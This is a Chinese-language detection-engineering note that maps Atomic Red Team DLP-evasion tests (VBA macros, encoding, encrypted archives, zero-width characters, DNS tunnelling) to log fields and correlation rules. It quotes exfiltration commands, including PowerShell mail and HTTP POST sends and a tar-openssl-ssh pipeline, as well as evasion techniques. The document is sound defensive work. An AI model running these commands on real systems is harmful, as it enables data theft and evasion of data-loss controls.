# DLP 规避观测：宏、编码、压缩、分块与不可见字符

范围：基于库内 Atomic Red Team T1027 测试 #5/#6 原文及相邻规避测试，整理数据外发在邮件网关、Web 代理、NDR 与端点 DLP 上的可观测字段、关联规则方向和误报边界。用于自有或授权环境的检测规则设计与只读核对，不写针对真实第三方的外发步骤、真实凭据或真实目标地址。上游原文见 [AtomicRedTeam/](上游原文/AtomicRedTeam/)，许可与校验见 [上游原文/README.md](上游原文/README.md) 与 [SHA256SUMS.txt](上游原文/SHA256SUMS.txt)。

相关入口：[端点DLP策略与事件](端点DLP策略与事件.md)、[网络出口DLP检测映射](网络出口DLP检测映射.md)、[AI 攻击检测](../../AI应用/检查卡/AI攻击检测.md)、[AI 数据外泄：Markdown/OOB 外泄与 ASCII smuggling](../../AI应用/AI数据外泄/README.md)、[T1027 混淆与编码载荷测试注释](../../检测响应/免杀与终端规避/T1027-混淆与编码载荷测试注释.md)。

## 1. 机制与材料拆解

上游统一为 `redcanaryco/atomic-red-team`，固定提交 `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6`，许可 MIT（原文 [LICENSE.txt](上游原文/AtomicRedTeam/LICENSE.txt)），取得时间 2026-12-24。以下文件路径与行号均指该提交下的归档原文。

### 1.1 T1027 测试 #5/#6：VBA 宏中的敏感数据与邮件/HTTP 外发

原文 [atomics/T1027/T1027.yaml](上游原文/AtomicRedTeam/atomics/T1027/T1027.yaml) 第 121–148 行（测试 #5 `DLP Evasion via Sensitive Data in VBA Macro over email`）与第 149–168 行（测试 #6 `DLP Evasion via Sensitive Data in VBA Macro over HTTP`）：

> `:123-125` `description: | Upon successful execution, an excel containing VBA Macro containing sensitive data will be sent outside the network using email. Sensitive data includes about around 20 odd simulated credit card numbers that passes the LUHN check.`
>
> `:152-153` `description: | Upon successful execution, an excel containing VBA Macro containing sensitive data will be sent outside the network using HTTP. Sensitive data includes about around 20 odd simulated credit card numbers that passes the LUHN check.`

两条测试的 `input_arguments.input_file.default` 均为 `PathToAtomicsFolder\T1027\src\T1027-cc-macro.xlsm`（`:132`、`:160`）；该文件含通过 Luhn 校验的模拟卡号，不是真实个人信息。执行器分别是：

```powershell
# T1027.yaml:147（#5）
Send-MailMessage -From #{sender} -To #{receiver} -Subject 'T1027_Atomic_Test' -Attachments "#{input_file}" -SmtpServer #{smtp_server}
```

```powershell
# T1027.yaml:167（#6）
Invoke-WebRequest -Uri #{ip_address} -Method POST -Body "#{input_file}" -UseBasicParsing
```

拆解与观测边界：

- `#5` 的附件是 `.xlsm` 容器，敏感值位于工作簿/VBA 宏内；仅按文件扩展名或明文正则扫描附件正文的 DLP 无法看到宏内拼接的卡号。测试默认 `smtp_server: 127.0.0.1`（`:144`）、`sender`/`receiver` 均为 `test@corp.com`（`:136`、`:140`），因此只能在隔离靶场将 SMTP 指向本地监听，不能把默认值当作真实外发目标。
- `#6` 的 `-Body "#{input_file}"` 实际上传的是**路径字符串**，不是文件内容；该测试验证的是「宏 + POST」这条观测链，不能据此断言网关收到了敏感负载。真实数据外发需要宏读取单元格并生成请求体，本库不写该实现步骤。
- 两条测试共同的可观测锚点是：Office 进程拉起 PowerShell（`Send-MailMessage`/`Invoke-WebRequest`）、`.xlsm` 附件或自定义 POST 请求、以及网关侧未命中内容分类的异常外发。

### 1.2 编码、加密与压缩改变内容检查面

原文 [atomics/T1027.013/T1027.013.yaml](上游原文/AtomicRedTeam/atomics/T1027.013/T1027.013.yaml)：

- `:13-18` 用 `[System.Convert]::FromBase64String` 解码固定 Base64 串（解码后为标准 EICAR 测试字符串）并 `Out-File` 写 `%temp%`；`:30-36` 用 `ConvertTo-SecureString -Key` 解密后再经 `[Runtime.InteropServices.Marshal]::PtrToStringBSTR` 写盘。两者都体现「解码/解密后才落盘」，落地前内容检查器看不到明文。
- `:64-78` 用 `zip -P "#{zip_password}"` 生成口令压缩包，`unzip -P` 解压后执行 `/tmp/art_payload.sh`；注释 `:43-45` 说明加密 ZIP 在解压前规避静态文件分析，默认口令 `infected`（`:54`）只是测试参数，不是凭据。
- [atomics/T1027/T1027.yaml](上游原文/AtomicRedTeam/atomics/T1027/T1027.yaml) `:29-36` 的 `base64 -d` 把 `/tmp/encoded.dat` 还原为 `/tmp/art.sh`；[atomics/T1048/T1048.yaml](上游原文/AtomicRedTeam/atomics/T1048/T1048.yaml) `:22` 的 `tar -zcvf - *` 与 `:50` 的 `tar czpf - /Users/* | openssl des3 -salt -pass #{password} | ssh ...` 展示压缩与加密管道直接进入传输通道，全程可能无明文落地文件。

因此检测不能只依赖落地文件扫描：需要把「解码/压缩/加密进程链」与「出口字节」按时间窗和主机身份关联。

### 1.3 不可见 Unicode 与 ASCII smuggling

原文 [atomics/T1027.018/T1027.018.yaml](上游原文/AtomicRedTeam/atomics/T1027.018/T1027.018.yaml)：

- `:18-23` 用 `[char]0x200B`（零宽空格）插入文件名，资源管理器显示与 `secret.txt` 视觉相同，实际路径字节不同；`:38-43` 用 `[char]0x200C`（零宽非连接符）后缀设置环境变量；`:58-63` 用 `[char]0x200D`（零宽连接符）拼接可执行文件名并启动，注释 `:52` 点明测试的是 EDR 对非归一化文件路径的处理能力。
- ASCII smuggling 的 Unicode Tags 区段 `U+E0000–U+E007F` 定义见 [AI 数据外泄 README](../../AI应用/AI数据外泄/README.md) 第 2 节与 [AI 攻击检测](../../AI应用/检查卡/AI攻击检测.md) 的「ASCII smuggling 与编码规避」段：不可渲染码点承载可见 ASCII 文本，人工复核与字符串规则易漏判；三个 RGI 旗帜标签序列为合法 emoji，判定前需剔除豁免。
- 对 DLP 的直接影响：附件名、邮件主题、URI、请求头与表单字段中的不可见字符会破坏「可见文本关键词匹配」，而网关记录的原始字节仍保留码点。日志归一化（NFKC/去零宽/去 Tags）应只在检测副本上做，原始字段保留以便复核。

### 1.4 分块、低慢与协议规避

[atomics/T1048/T1048.yaml](上游原文/AtomicRedTeam/atomics/T1048/T1048.yaml) `:52-98` 的 DNS 隧道测试含 `-t #{time}`（默认 `500` 毫秒，`-t 500` 表示请求间隔）与 `-b32`（Base32 编码，注释 `:82` 说明部分解析器要求 Base32）；单请求体积很小，无法靠「单请求大上传」阈值发现。与之互补的 [网络出口DLP检测映射](网络出口DLP检测映射.md) 已给出分块上传与长连接基线，本页补充编码与不可见字符侧的规则方向。

## 2. 检测观测与核对清单

字段命名遵循 [网络出口DLP检测映射](网络出口DLP检测映射.md) 的纠偏：Zeek `http.log` 用 `request_body_len`/`response_body_len`，`orig_bytes` 属于 `conn.log`；`files.log` 才有 `mime_type`、`filename`、`seen_bytes`、`total_bytes`、`sha256`。端点 DLP 的 `Activity`、`PolicyName`、`RuleName` 等来自统一审核日志 `AuditData`，具体枚举随产品版本调整（写卡时核对）。

| 信号 | 日志/事件字段 | 关联规则方向 | 误报边界 | ATT&CK ID |
| --- | --- | --- | --- | --- |
| 宏文档拉起邮件/HTTP 客户端 | Sysmon 1 `ParentImage`、`Image`、`CommandLine`；Sysmon 11 `TargetFilename`；Purview `Activity`、`PolicyName`、`RuleName` | 父进程为 Excel/Word 且子进程命令行含 `Send-MailMessage`、`Invoke-WebRequest`、`-Method POST`；同一主机 5 分钟内出现 `.xlsm` 写入 + 外发 | 合法业务宏导出报表、自动邮件通知；须按签名宏与业务白名单降噪 | 写卡时核对（T1027 系列） |
| 附件类型与内容分类不一致 | 邮件网关 `subject`、`attachment_name`、`attachment_size`、`mime_part_count`、`dlp_verdict`；`files.log` `mime_type`、`filename`、`sha256` | `.xlsm`/`.zip`/`.7z` 附件命中「未分类」或「仅审计」但正文含结构化数据特征；与同主体历史附件类型基线比较 | 常规 Office 报表与加密合同；加密容器无正文可见性，不能由「未命中」推断泄露 | 写卡时核对 |
| 解码/解密/解压后写盘再外发 | PowerShell 4104 `ScriptBlockText`；Sysmon 11/15 `TargetFilename`、`Contents`；`files.log` `mime_type`、`seen_bytes`、`total_bytes` | `FromBase64String`、`ConvertTo-SecureString`、`zip -P`/`unzip -P` 紧跟写盘与外连，且落地文件哈希与压缩容器哈希不同 | EICAR 与软件安装包自带解压器；仅字符串命中不足以定性 | 写卡时核对（T1027.013） |
| 文件名/环境变量不可见字符 | Sysmon 1 `CommandLine`、Sysmon 11 `TargetFilename`、Purview `FileName`、代理 `uri` 的原始码点 | 检测 `U+200B`–`U+200D`、`U+FEFF`、`U+E0000`–`U+E007F`；先剔除三个 RGI 旗帜序列；比较归一化前后长度差 | 合法 emoji 区域标签、组合字符与多语言文件名；Unicode 归一化会改变哈希，须保留原始值 | 写卡时核对（T1027.018） |
| 编码/压缩/小包高频外传 | `http.log` `method`、`host`、`uri`、`request_body_len`、`orig_mime_types`；`conn.log` `orig_bytes`、`duration`；`dns.log` `query`、`qtype` | 同一 `id.orig_h` 在固定间隔发送相近大小请求，或 Base32/长标签子域高频查询；按主机 30 天基线 P99 与目的域名信誉联合判定 | 心跳监控、遥测上报、DNS 动态解析、CDN；按业务域名与端口白名单排除 | 写卡时核对 |

核对清单（仅只读核对，不执行上游命令）：

- [ ] 核对端点 DLP 的 `AuditData` 是否记录 `Activity`、`PolicyName`、`RuleName`、`FileName`，以及宏/脚本活动是否纳入审核范围；字段名与枚举按现场版本核对。
- [ ] 核对代理/NDR 是否保留 `http.log` 的 `request_body_len` 与 `orig_filenames`、`files.log` 的 `sha256`，并确认已开启时钟同步与 NAT 映射，避免与端点事件错配。
- [ ] 核对邮件网关是否对 `.xlsm` 做宏内容提取与附件哈希记录；若只做扩展名分类，应在规则中显式标注该盲区。
- [ ] 核对不可见字符检测在归一化前后均保存原始字段，且已排除 RGI 旗帜标签豁免。
- [ ] 所有 ATT&CK ID 写卡时核对；上表未凭记忆回填具体编号，避免与 v19/v20 改号冲突（见 [四矩阵目录](../../红队与对抗/方法论/ATT&CK/四矩阵目录.md)）。

### 2.1 误报与证据边界

- 上游测试 #6 的 `-Body "#{input_file}"` 只发送路径字符串，不能作为「内容绕过成功」的实测证据；本页结论为静态摘录与字段映射推导，未在本机运行任何外发命令，未采集真实流量或 DLP 事件。
- 「未命中敏感规则」不是「DLP 被绕过」的充分证据：加密容器与 TLS 不解密时缺少正文可见性，需要结合进程链、目的信誉和账户行为综合判断。
- 规则中的字节阈值、时间窗与白名单均为占位示例，上线前须用授权环境的基线数据校准。

## 3. 来源与许可

- 上游代码与测试定义：`redcanaryco/atomic-red-team`，固定提交 `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6`，来源 `https://github.com/redcanaryco/atomic-red-team`；取得时间 2026-12-24；许可 MIT（[LICENSE.txt](上游原文/AtomicRedTeam/LICENSE.txt)）。归档文件：`atomics/T1027/T1027.yaml`、`atomics/T1027.013/T1027.013.yaml`、`atomics/T1027.018/T1027.018.yaml`、`atomics/T1048/T1048.yaml`；校验见 [SHA256SUMS.txt](上游原文/SHA256SUMS.txt)。
- 交叉引用：库内 [端点DLP策略与事件](端点DLP策略与事件.md)、[网络出口DLP检测映射](网络出口DLP检测映射.md)、[AI 数据外泄 README](../../AI应用/AI数据外泄/README.md)（其上游含 promptfoo/NVIDIA garak/PyRIT 的 ASCII smuggling 原文与许可说明）。
- 本文为项目原创补写，采用 MIT；适用条件：仅用于自有或授权环境的检测规则设计与离线核对，不含真实外发凭据与目标。证据状态：**静态摘录**。
